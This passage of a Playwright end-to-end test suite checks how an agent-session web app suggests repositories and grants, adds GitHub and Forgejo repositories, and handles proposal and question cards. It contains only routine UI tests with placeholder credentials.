});

test('with one work graph, a new session plans in it unless it is left out', async ({ page }) => {
  for (const keep of [true, false]) {
    await openNewSession(page);
    const card = page.getByTestId('starting-card');
    const graph = card.getByTestId('starting-graph').getByRole('checkbox', { name: 'work: sloppod' });
    await expect(graph).toBeChecked();
    if (!keep) await graph.click();
    await page.getByRole('textbox', { name: 'Prompt' }).fill(`Pick up the next item (${keep})`);
    await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
    await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    const work = page.getByTestId('grants').getByTestId('grant-work');
    if (keep) await expect(work).toContainText('propose plan changes');
    else await expect(work).toHaveCount(0);
  }
});

test('the card filters a repository row as you type', async ({ page }) => {
  await openNewSession(page);
  const card = page.getByTestId('starting-card');
  await page.getByRole('textbox', { name: 'Prompt' }).fill('Fix the build in bo0tzz/sloppod');
  const filter = card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' });
  await expect(filter).toHaveValue('bo0tzz/sloppod');

  await filter.click();
  await filter.fill('mem');
  await expect(page.getByRole('option', { name: 'bo0tzz/memini' })).toBeVisible();
  await expect(page.getByRole('option', { name: 'immich-app/static-pages' })).toHaveCount(0);
  await filter.press('Enter');
  await expect(filter).toHaveValue('bo0tzz/memini');
});

// Holds the suggestion for `prompt` back for `ms`, as a slow runtime does.
async function delaySuggestion(page: Page, prompt: string, ms: number) {
  await page.route('**/api/v1/sessions/suggest', async (route) => {
    const { prompt: asked } = route.request().postDataJSON();
    if (asked === prompt) await new Promise((resolve) => setTimeout(resolve, ms));
    // The page may be gone by then, after a test that doesn't wait for it.
    await route.continue().catch(() => {});
  });
}

test('what can be chosen comes from the empty draft, however late it answers', async ({ page }) => {
  await delaySuggestion(page, '', 2500);
  await openNewSession(page);
  await page.getByRole('textbox', { name: 'Prompt' }).fill('Fix the build in bo0tzz/sloppod');
  const card = page.getByTestId('starting-card');
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/sloppod, named in your message');
  // The answer for the draft came first; the empty draft's, later, changes nothing.
  await page.waitForTimeout(2500);
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/sloppod');
  await expect(card.getByTestId('capability-github').getByRole('checkbox')).toBeChecked();
  await expect(card.getByTestId('capability-packages').getByRole('checkbox')).toBeChecked();
});

test('the card shows while the suggestion for a draft typed before the empty one answered is on its way', async ({ page }) => {
  await page.route('**/api/v1/sessions/suggest', async (route) => {
    const { prompt } = route.request().postDataJSON();
    await new Promise((resolve) => setTimeout(resolve, prompt === '' ? 1000 : 60_000));
    await route.continue().catch(() => {});
  });
  await openNewSession(page);
  await page.getByRole('textbox', { name: 'Prompt' }).fill('Fix the build in bo0tzz/sloppod');
  const card = page.getByTestId('starting-card');
  await expect(card).toBeVisible({ timeout: 3000 });
  await expect(card.getByTestId('capability-github').getByRole('checkbox')).toBeChecked();
});

test('without the App’s repositories, sending says so once and then starts without a repository', async ({ page }) => {
  await page.route('**/api/v1/sessions/suggest', async (route) => {
    const response = await route.fetch();
    const set = await response.json();
    await route.fulfill({ response, json: { ...set, repo: null, repo_from: null, repos_error: 'listing the repositories your GitHub App reaches failed; try again' } });
  });
  await openNewSession(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Fix the build in bo0tzz/sloppod');
  const card = page.getByTestId('starting-card');
  await expect(card.getByTestId('capability-github').getByRole('checkbox')).toBeChecked();
  await expect(page.getByTestId('composer-error')).toContainText('listing the repositories your GitHub App reaches failed');
  let created = 0;
  page.on('request', (request) => {
    if (request.url().endsWith('/api/v1/sessions') && request.method() === 'POST') created++;
  });
  await box.press('Enter');
  await expect(page.getByTestId('composer-error')).toContainText('Send again to start without a repository');
  await expect(box).toHaveValue('Fix the build in bo0tzz/sloppod');
  expect(created).toBe(0);
  const sent = page.waitForRequest((request) => request.url().endsWith('/api/v1/sessions') && request.method() === 'POST');
  await box.press('Enter');
  const grants: { capability: string }[] = (await sent).postDataJSON().grants;
  expect(grants.map((grant) => grant.capability)).not.toContain('repo');
  expect(grants.map((grant) => grant.capability)).toContain('github');
});

test('codex is offered in the card, but off unless chosen', async ({ page }) => {
  const login = await addCredential(page, 'chatgpt', 'Starting');
  try {
    await openNewSession(page);
    const card = page.getByTestId('starting-card');
    const codex = card.getByTestId('capability-codex').getByRole('checkbox');
    await expect(codex).not.toBeChecked();
    await expect(card.getByTestId('capability-packages').getByRole('checkbox')).toBeChecked();
    await codex.click();
    const box = page.getByRole('textbox', { name: 'Prompt' });
    await box.fill('Fix the build in bo0tzz/sloppod');
    await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/sloppod, named in your message');
    await expect(codex).toBeChecked();
    const created = page.waitForRequest((request) => request.url().endsWith('/api/v1/sessions') && request.method() === 'POST');
    await box.press('Enter');
    const grants: { capability: string }[] = (await created).postDataJSON().grants;
    expect(grants.map((grant) => grant.capability)).toContain('codex');
  } finally {
    await page.request.delete(`/api/v1/credentials/${login}`);
  }
});

test('starting sub-sessions is offered in the card, but off unless chosen', async ({ page }) => {
  await openNewSession(page);
  const card = page.getByTestId('starting-card');
  const spawn = card.getByTestId('capability-subsessions').getByRole('checkbox');
  await expect(spawn).toBeVisible();
  await expect(spawn).not.toBeChecked();
  await spawn.click();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Fix the build in bo0tzz/sloppod');
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/sloppod, named in your message');
  await expect(spawn).toBeChecked();
  const created = page.waitForResponse((response) => response.url().endsWith('/api/v1/sessions') && response.request().method() === 'POST');
  await box.press('Enter');
  const response = await created;
  expect((response.request().postDataJSON().grants as { capability: string }[]).map((grant) => grant.capability)).toContain('subsessions');
  const session: { grants: { capability: string }[] } = await response.json();
  expect(session.grants.map((grant) => grant.capability)).toContain('subsessions');
});

test('an answer for an earlier draft never replaces the card for a later one', async ({ page }) => {
  await delaySuggestion(page, 'Fix the build in bo0tzz/sloppod', 2000);
  await openNewSession(page);
  const card = page.getByTestId('starting-card');
  await expect(card).toBeVisible();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  const earlier = page.waitForResponse((response) => response.url().endsWith('/sessions/suggest') && response.request().postDataJSON().prompt.startsWith('Fix'));
  await box.fill('Fix the build in bo0tzz/sloppod');
  await page.waitForRequest((request) => request.url().endsWith('/sessions/suggest') && request.postDataJSON().prompt.startsWith('Fix'));
  // Typed again while the first answer is on its way, so that it lands while the new draft waits to be asked about.
  await page.waitForTimeout(1500);
  await box.fill('Tidy up bo0tzz/memini');
  await earlier;
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/memini, named in your message');
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/memini');
});

test('sending before the suggestion for the message is in uses that suggestion', async ({ page }) => {
  await openNewSession(page);
  await expect(page.getByTestId('starting-card')).toBeVisible();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Fix the build in bo0tzz/sloppod');
  const created = page.waitForRequest((request) => request.url().endsWith('/api/v1/sessions') && request.method() === 'POST');
  await box.press('Enter');
  // No title of the user's: the agent names the session once it knows the task.
  expect((await created).postDataJSON().title).toBeUndefined();
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/sloppod');
  await expect(page.getByTestId('session-title')).toHaveText('Fix the build in bo0tzz/sloppod');
});

test('a session starts with the suggestion for the message sent, though the draft changed while it waited', async ({ page }) => {
  await delaySuggestion(page, 'Fix the build in bo0tzz/sloppod', 2000);
  await openNewSession(page);
  await expect(page.getByTestId('starting-card')).toBeVisible();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Fix the build in bo0tzz/sloppod');
  await box.press('Enter');
  // The suggestion for that message is slow; typing another one meanwhile gets its own, which comes first.
  await box.fill('Tidy up bo0tzz/memini');
  await expect(page.getByTestId('starting-source')).toHaveText('Added bo0tzz/memini, named in your message');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  await expect(page.getByTestId('session-title')).toHaveText('Fix the build in bo0tzz/sloppod');
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/sloppod');
});

test('sending waits for a slow suggestion for the message', async ({ page }) => {
  await delaySuggestion(page, 'Fix the build in bo0tzz/sloppod', 2000);
  await openNewSession(page);
  await expect(page.getByTestId('starting-card')).toBeVisible();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Fix the build in bo0tzz/sloppod');
  await box.press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/, { timeout: 8000 });
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/sloppod');
});

test('a slow suggestion still gives the repository when only the work graph was changed', async ({ page }) => {
  await delaySuggestion(page, 'Fix the build in bo0tzz/sloppod', 2000);
  await openNewSession(page);
  const card = page.getByTestId('starting-card');
  await card.getByTestId('starting-graph').getByRole('checkbox', { name: 'work: sloppod' }).click();
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Fix the build in bo0tzz/sloppod');
  await box.press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/, { timeout: 8000 });
  // The suggestion fills in the repository; the graph left out stays out.
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/sloppod');
  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  await expect(page.getByTestId('grants').getByTestId('grant-work')).toHaveCount(0);
});

test('choosing no repository sends none, though the message names one', async ({ page }) => {
  await openNewSession(page);
  const card = page.getByTestId('starting-card');
  await page.getByRole('textbox', { name: 'Prompt' }).fill('Fix the build in bo0tzz/sloppod');
  await expect(card.getByTestId('starting-repo').getByRole('combobox', { name: 'Repository' })).toHaveValue('bo0tzz/sloppod');
  await expect(card.getByTestId('starting-source')).toHaveText('Added bo0tzz/sloppod, named in your message');
  await card.getByRole('button', { name: 'Remove repository' }).click();
  // It's no longer there, so the card no longer says it added it.
  await expect(card.getByTestId('starting-source')).toHaveText('');
  await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  await expect(page.getByTestId('session-subtitle')).toHaveText('No repository');
});

test('a suggestion never leaves out a grant that is on by default', async ({ page }) => {
  await openNewSession(page);
  const card = page.getByTestId('starting-card');
  const answered = page.waitForResponse((response) => response.url().endsWith('/sessions/suggest') && response.request().postDataJSON().prompt.startsWith('question'));
  await page.getByRole('textbox', { name: 'Prompt' }).fill('question: how does the library behave?');
  await answered;
  // A question names no repository, so nothing is added; GitHub and packages stay on all the same.
  await expect(card.getByTestId('starting-source')).toHaveText('');
  await expect(card.getByTestId('starting-repo')).toHaveCount(0);
  await expect(card.getByTestId('capability-packages').getByRole('checkbox')).toBeChecked();
  await expect(card.getByTestId('capability-github').getByRole('checkbox')).toBeChecked();
  const created = page.waitForRequest((request) => request.url().endsWith('/api/v1/sessions') && request.method() === 'POST');
  await page.getByRole('textbox', { name: 'Prompt' }).press('Enter');
  const grants: { capability: string }[] = (await created).postDataJSON().grants;
  expect(grants.map((grant) => grant.capability)).toEqual(expect.arrayContaining(['github', 'packages']));
});

test('adds a repository from the session menu', async ({ page }) => {
  await createSession(page, 'Just chat for now');
  await expect(page.getByTestId('session-subtitle')).toHaveText('No repository');

  const picker = page.getByTestId('add-repo');
  const openPicker = async () => {
    await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
    await picker.getByRole('combobox').click();
  };
  await openPicker();
  await page.getByRole('option', { name: 'bo0tzz/memini' }).click();
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/memini');

  // Repositories the session already has aren't offered again.
  await openPicker();
  await expect(page.getByRole('option', { name: 'bo0tzz/sloppod' })).toBeVisible();
  await expect(page.getByRole('option', { name: 'bo0tzz/memini' })).toHaveCount(0);
});

test('the repository picker is filtered by typing, and Enter picks what is left', async ({ page }) => {
  await createSession(page, 'Just chat for now');
  await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
  const filter = page.getByTestId('add-repo').getByRole('combobox', { name: 'Repository' });

  await filter.click();
  await expect(page.getByRole('option', { name: 'immich-app/static-pages' })).toBeVisible();
  await filter.fill('mem');
  await expect(page.getByRole('option', { name: 'bo0tzz/memini' })).toBeVisible();
  await expect(page.getByRole('option', { name: 'immich-app/static-pages' })).toHaveCount(0);

  // Enter takes the match the filter leaves, and Enter again adds the repository.
  await filter.press('Enter');
  await expect(filter).toHaveValue('bo0tzz/memini');
  await filter.press('Enter');
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/memini');
});

test('Enter in the owner/name field adds the repository', async ({ page }) => {
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'wide', secret: 'github_pat_many', config: {} },
  });
  try {
    await createSession(page, 'Just chat for now');
    await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
    const picker = page.getByTestId('add-repo');
    await picker.getByRole('combobox', { name: 'Act as' }).click();
    await page.getByRole('option', { name: 'bo0tzz (wide)' }).click();
    await picker.getByTestId('unlisted-repo').fill('someone/else');
    await picker.getByTestId('unlisted-repo').press('Enter');
    await expect(page.getByTestId('session-subtitle')).toHaveText('someone/else');
  } finally {
    await deleteGitHubTokens(page);
  }
});

test("adds a repository as one of the user's GitHub tokens", async ({ page }) => {
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'mine', secret: 'github_pat_x', config: {} },
  });
  await createSession(page, 'Just chat for now');

  const picker = page.getByTestId('add-repo');
  const openPicker = async () => {
    await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
  };
  await openPicker();
  await expect(picker.getByText('What the session pushes there is attributed to that person.')).toHaveCount(0);
  await picker.getByRole('combobox', { name: 'Act as' }).click();
  await page.getByRole('option', { name: 'bo0tzz (mine)' }).click();
  await expect(picker.getByText('What the session pushes there is attributed to that person.')).toBeVisible();

  // The token's repositories are offered, not the App's.
  await picker.getByRole('combobox', { name: 'Repository' }).click();
  await expect(page.getByRole('option', { name: 'bo0tzz/memini' })).toHaveCount(0);
  await page.getByRole('option', { name: 'bo0tzz/dotfiles' }).click();
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/dotfiles');

  await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
  await expect(page.getByRole('dialog').getByText('as bo0tzz')).toBeVisible();
  await page.keyboard.press('Escape');

  // It isn't offered again to the same token, but the App can still have it.
  await openPicker();
  await picker.getByRole('combobox', { name: 'Act as' }).click();
  await page.getByRole('option', { name: 'bo0tzz (mine)' }).click();
  await picker.getByRole('combobox', { name: 'Repository' }).click();
  await expect(page.getByRole('option', { name: 'bo0tzz/sloppod' })).toBeVisible();
  await expect(page.getByRole('option', { name: 'bo0tzz/dotfiles' })).toHaveCount(0);
  await page.keyboard.press('Escape');

  // Nor is it offered to the App: adding it without the token would leave the grant acting as the person.
  await picker.getByRole('combobox', { name: 'Act as' }).click();
  await page.getByRole('option', { name: 'The GitHub App' }).click();
  await picker.getByRole('combobox', { name: 'Repository' }).click();
  await expect(page.getByRole('option', { name: 'bo0tzz/sloppod' })).toBeVisible();
  await expect(page.getByRole('option', { name: 'bo0tzz/dotfiles' })).toHaveCount(0);

  await deleteGitHubTokens(page);
});

test('a GitHub token is read again when picked, so a repository given it since is offered', async ({ page }) => {
  // Its first read, when it's added, is before bo0tzz/fresh was given it on GitHub.
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'widened', secret: 'github_pat_widened_picker', config: {} },
  });
  try {
    await createSession(page, 'Just chat for now');
    const picker = page.getByTestId('add-repo');
    await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
    await picker.getByRole('combobox', { name: 'Act as' }).click();
    await page.getByRole('option', { name: 'bo0tzz (widened)' }).click();
    await picker.getByRole('combobox', { name: 'Repository' }).click();
    await page.getByRole('option', { name: 'bo0tzz/fresh' }).click();
    await page.getByRole('button', { name: 'Add', exact: true }).click();
    await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/fresh');
  } finally {
    await deleteGitHubTokens(page);
  }
});

test("a token's writable repositories come first, and the rest are marked", async ({ page }) => {
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'mine', secret: 'github_pat_x', config: {} },
  });
  try {
    await createSession(page, 'Just chat for now');
    await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
    const picker = page.getByTestId('add-repo');
    await picker.getByRole('combobox', { name: 'Act as' }).click();
    await page.getByRole('option', { name: 'bo0tzz (mine)' }).click();
    await picker.getByRole('combobox', { name: 'Repository' }).click();
    // What the token can push to is offered first; what it can't is marked, and still offered: the session can read it.
    await expect(page.getByTestId('repo-options').getByRole('option')).toHaveText(['bo0tzz/dotfiles', 'bo0tzz/sloppod (read-only)']);
    await page.getByRole('option', { name: 'bo0tzz/sloppod (read-only)' }).click();
    await page.getByRole('button', { name: 'Add', exact: true }).click();
    await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/sloppod');
  } finally {
    await deleteGitHubTokens(page);
  }
});

test('a token added before its writable repositories were kept offers them unmarked', async ({ page }) => {
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'older', secret: 'github_pat_older', config: {} },
  });
  try {
    await createSession(page, 'Just chat for now');
    await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
    const picker = page.getByTestId('add-repo');
    await picker.getByRole('combobox', { name: 'Act as' }).click();
    await page.getByRole('option', { name: 'bo0tzz (older)' }).click();
    await picker.getByRole('combobox', { name: 'Repository' }).click();
    // Nothing is marked, and the order is GitHub's, as before #352.
    await expect(page.getByTestId('repo-options').getByRole('option')).toHaveText(['bo0tzz/sloppod', 'bo0tzz/dotfiles']);
  } finally {
    await deleteGitHubTokens(page);
  }
});

test('a token that reaches more repositories than it lists can add one that is not listed', async ({ page }) => {
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'wide', secret: 'github_pat_many', config: {} },
  });
  await createSession(page, 'Just chat for now');
  await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();

  const picker = page.getByTestId('add-repo');
  await picker.getByRole('combobox', { name: 'Act as' }).click();
  await page.getByRole('option', { name: 'bo0tzz (wide)' }).click();
  await picker.getByTestId('unlisted-repo').fill('someone/else');
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(page.getByTestId('session-subtitle')).toHaveText('someone/else');

  // The listed repositories are still offered, and a name that isn't one is refused.
  await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
  await picker.getByRole('combobox', { name: 'Act as' }).click();
  await page.getByRole('option', { name: 'bo0tzz (wide)' }).click();
  await picker.getByRole('combobox', { name: 'Repository' }).click();
  await expect(page.getByRole('option', { name: 'bo0tzz/dotfiles' })).toBeVisible();
  await page.keyboard.press('Escape');
  await picker.getByTestId('unlisted-repo').fill('not a repository');
  await page.getByRole('button', { name: 'Add', exact: true }).click();
  await expect(picker.getByText("doesn't reach not a repository")).toBeVisible();

  await deleteGitHubTokens(page);
});

test('adds a repository on a Forgejo, one that is not listed only by its whole name (ADR 40)', async ({ page }) => {
  const mine = await addForgejo(page, 'personal', 'me', 'forgejo-many');
  const bot = await addForgejo(page, 'bot', 'robots');
  try {
    const id = await createSession(page, 'Just chat for now');
    const picker = page.getByTestId('add-repo');
    const actAs = async (option: string) => {
      await picker.getByRole('combobox', { name: 'Act as' }).click();
      await page.getByRole('option', { name: option }).click();
    };
    await (await sessionDetails(page)).getByRole('button', { name: 'Add repository…' }).click();
    // The runtime lists the bot's beside the App's, but the App doesn't reach them.
    await picker.getByRole('combobox', { name: 'Repository' }).click();
    await expect(page.getByRole('option', { name: 'bo0tzz/memini' })).toBeVisible();
    await expect(page.getByRole('option', { name: /forge\/tools/ })).toHaveCount(0);
    await page.keyboard.press('Escape');
    await actAs('sloppod-bot @ git.example.com (bot, robots)');
    await expect(picker.getByText('attributed to that bot')).toBeVisible();
    await expect(picker.getByTestId('unlisted-repo')).toHaveCount(0);
    await picker.getByRole('combobox', { name: 'Repository' }).click();
    await expect(page.getByTestId('repo-options').getByRole('option')).toHaveText([
      'git.example.com/forge/tools',
      'git.example.com/forge/docs (read-only)',
    ]);
    await page.keyboard.press('Escape');

    await actAs('bo0tzz @ git.example.com (personal, me)');
    await expect(picker.getByText('attributed to that person')).toBeVisible();
    await expect(picker.getByText('git.example.com decides whether it reaches this one.')).toBeVisible();
    const other = picker.getByTestId('unlisted-repo');
    await expect(other).toHaveAttribute('placeholder', 'git.example.com/owner/name');
    await other.fill('someone/else');
    await other.press('Enter');
    await expect(picker.getByText("doesn't reach someone/else")).toBeVisible();
    await other.fill('git.example.com/someone/else');
    await other.press('Enter');

    // Its board is at its whole name, and links lead to its Forgejo.
    const subtitle = page.getByTestId('session-subtitle');
    await expect(subtitle).toHaveText('git.example.com/someone/else');
    await expect((await sessionDetails(page)).getByTestId('info-repo').getByRole('link').nth(1)).toHaveAttribute(
      'href',
      `https://git.example.com/someone/else/src/branch/sloppod/${id.slice(0, 8)}`,
    );
    await page.request.post(`/_mock/board?session=${id}`, {
      data: { branches: [{ branch: 'sloppod/x', files: ['a.ts'] }], pull_requests: [{ number: 7, branch: 'sloppod/x' }] },
    });
    await page.goto(`/sessions/${id}`);
    await subtitle.getByText('git.example.com/someone/else').click();
    await expect(page).toHaveURL(/\/repos\/git\.example\.com\/someone\/else$/);
    await expect(page.getByTestId('board-session').getByRole('link', { name: '#7' })).toHaveAttribute(
      'href',
      'https://git.example.com/someone/else/pulls/7',
    );
  } finally {
    await mine.remove();
    await bot.remove();
  }
});

test('a request for a repository on a Forgejo says which bot it would be as (ADR 40)', async ({ page }) => {
  const bot = await addForgejo(page, 'bot', 'robots');
  try {
    const session: { id: string } = await (
      await page.request.post('/api/v1/sessions', { data: { prompt: 'Request a repository: git.example.com/forge/tools', repo: null } })
    ).json();
    await page.goto(`/sessions/${session.id}`);
    const card = page.getByTestId('proposal-card');
    await expect(card).toContainText(`push sloppod/${session.id.slice(0, 8)} to git.example.com/forge/tools as your bot sloppod-bot`);
    await card.getByRole('button', { name: 'Grant write', exact: true }).click();
    await expect(page.getByTestId('session-subtitle')).toHaveText('git.example.com/forge/tools');
    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    await expect(page.getByTestId('grants').getByTestId('grant-repo')).toContainText('as sloppod-bot');
  } finally {
    await bot.remove();
  }
});

test('a request to act as the user on a Forgejo says so', async ({ page }) => {
  const mine = await addForgejo(page, 'personal', 'me');
  try {
    await createSession(page, 'Act as me on git.example.com/forge/tools');
    const card = page.getByTestId('proposal-card');
    await expect(card.getByTestId('proposal-card-title')).toHaveText('Act as bo0tzz on git.example.com/forge/tools');
    await expect(card).toContainText("with your own Forgejo token: git, Forgejo's API");
    await card.getByRole('button', { name: 'Act as you', exact: true }).click();
    await expect(page.getByTestId('session-subtitle')).toHaveText('git.example.com/forge/tools');
  } finally {
    await mine.remove();
  }
});

test('shows a proposal of an unknown kind generically', async ({ page }) => {
  const sessions: { id: string; title: string }[] = await (await page.request.get('/api/v1/sessions')).json();
  const session = sessions.find((candidate) => candidate.title === 'Park and wake')!;
  await page.goto(`/sessions/${session.id}`);

  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'kube.apply');
  await card.getByRole('button', { name: 'Review' }).click();
  await expect(page.getByTestId('proposal-payload')).toContainText('"cluster": "home"');
  await page.getByRole('button', { name: 'Reject…' }).click();
  await page.getByRole('button', { name: 'Reject', exact: true }).click();
  await expect(page.getByTestId('proposal-detail')).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText('Your proposal was rejected');
});

const questionCard = (page: Page) => page.getByTestId('question-card');
const questionField = (page: Page, key: string) => questionCard(page).locator(`[data-key="${key}"]`);

test("Esc on a question card keeps the agent's questions; the composer's Esc still stops the turn", async ({ page }) => {
  await createSession(page, 'Please ask me how to do it');
  await expect(questionCard(page)).toBeVisible();
  // The card takes focus when it appears, so a stray Esc goes to it.
  await expect(questionCard(page)).toBeFocused();
  await page.keyboard.press('Escape');
  await expect(questionCard(page)).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'waiting');

  // Nor does Esc from one of its options.
  const option = questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ });
  await option.check();
  await page.keyboard.press('Escape');
  await expect(questionCard(page)).toBeVisible();
  await expect(option).toBeChecked();

  await page.getByRole('textbox', { name: 'Prompt' }).focus();
  await page.keyboard.press('Escape');
  await expect(questionCard(page)).toBeHidden();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
});

test("a question card leaves the composer focused while something's being written there", async ({ page, context }) => {
  const id = await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  const prompt = page.getByRole('textbox', { name: 'Prompt' });
  await prompt.fill('half a thought');
  // The question comes from a message sent in another tab.
  const other = await context.newPage();
  await other.goto(`/sessions/${id}`);
  const otherPrompt = other.getByRole('textbox', { name: 'Prompt' });
  await otherPrompt.fill('Please ask me how to do it');
  await otherPrompt.press('Enter');
  await expect(questionCard(page)).toBeVisible();
  await expect(prompt).toBeFocused();
  await expect(prompt).toHaveValue('half a thought');
  await expect(questionCard(other)).toBeFocused();
});

test('answers questions from the agent, in every tab', async ({ page, context }) => {
  const sent: string[] = [];
  page.on('websocket', (socket) => socket.on('framesent', ({ payload }) => sent.push(String(payload))));
  const id = await createSession(page, 'Please ask me how to do it');
  const other = await context.newPage();
  await other.goto(`/sessions/${id}`);

  await expect(questionCard(page)).toContainText('Please answer the following questions.');
  await expect(questionCard(other)).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'waiting');
  await expect(page.getByTestId('activity')).toHaveText('Waiting for your answer');

  // One question at a time: the second one, and its option descriptions, wait for Next.
  await expect(questionCard(page).getByTestId('question-step')).toHaveText('Question 1 of 2');
  await expect(questionField(page, 'question_1')).toHaveCount(0);
  await expect(questionCard(page).getByRole('button', { name: 'Answer' })).toHaveCount(0);

  const backoff = questionField(page, 'question_0');
  await expect(backoff).toContainText('Backoff');
  await expect(backoff).toContainText('Which backoff strategy should reconnects use?');
  await expect(backoff).toContainText('Double the delay after each failure');
  await backoff.getByRole('radio', { name: /Exponential/ }).check();
  await expect(backoff.getByTestId('option-preview')).toContainText('Math.min(500 * 2 ** attempt');
  await questionCard(page).getByRole('button', { name: 'Next' }).click();
  await expect(questionCard(page).getByTestId('question-step')).toHaveText('Question 2 of 2');
  await expect(questionField(page, 'question_0')).toHaveCount(0);
  await expect(questionCard(page)).not.toContainText('Double the delay after each failure');

  // Back keeps what was picked.
  await questionCard(page).getByRole('button', { name: 'Back' }).click();
  await expect(questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ })).toBeChecked();
  await questionCard(page).getByRole('button', { name: 'Next' }).click();

  const tests = questionField(page, 'question_1');
  await tests.getByRole('checkbox', { name: /Unit/ }).check();
  await tests.getByRole('checkbox', { name: /End-to-end/ }).check();
  await questionField(page, 'question_1_custom').getByRole('textbox').fill('Load tests');
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();

  await expect(questionCard(page)).toBeHidden();
  await expect(questionCard(other)).toBeHidden();
  await expect(agentMessages(page).filter({ hasText: 'Backoff: Exponential.' })).toContainText(
    'Tests: Unit, End-to-end, Load tests.',
  );
  const answer = sent.find((frame) => frame.includes('"action":"accept"'));
  expect(JSON.parse(answer!).result).toEqual({
    action: 'accept',
    content: { question_0: 'Exponential', question_1: ['Unit', 'End-to-end'], question_1_custom: 'Load tests' },
  });
});

test('Enter in the "Other" field moves on, and on the last question submits the answers', async ({ page }) => {
  await createSession(page, 'Ask me before you start');
  await questionField(page, 'question_0_custom').getByRole('textbox').press('Enter');
  await expect(questionCard(page).getByTestId('question-step')).toHaveText('Question 2 of 2');
  const other = questionField(page, 'question_1_custom').getByRole('textbox');
  await other.fill('Load tests');
  await other.press('Enter');
  await expect(questionCard(page)).toBeHidden();
  await expect(agentMessages(page).filter({ hasText: 'Tests: Load tests.' })).toBeVisible();
});

test('skips questions from the agent', async ({ page }) => {
  await createSession(page, 'Ask me first');
  await questionCard(page).getByRole('button', { name: 'Skip' }).click();
  await expect(questionCard(page)).toBeHidden();
  await expect(agentMessages(page).filter({ hasText: 'You skipped the questions' })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
});

test('stopping the turn cancels its question', async ({ page }) => {
  await createSession(page, 'Ask me first');
  await expect(questionCard(page)).toBeVisible();
  await page.getByRole('button', { name: 'Stop' }).click();
  await expect(questionCard(page)).toBeHidden();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
});

test('a question asked with ask_user outlives the turn and a stop', async ({ page }) => {
  await createSession(page, 'Use ask_user about the backoff, and keep working');
  await expect(questionCard(page)).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'working');
  await page.getByRole('button', { name: 'Stop' }).click();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  await expect(questionCard(page)).toBeVisible();

  await questionField(page, 'question_0_custom').getByRole('textbox').fill('Exponential, capped');
  await questionCard(page).getByRole('button', { name: 'Answer' }).click();
  await expect(questionCard(page)).toBeHidden();
  await expect(page.getByText('sloppod: the user answered your question:', { exact: false })).toBeVisible();
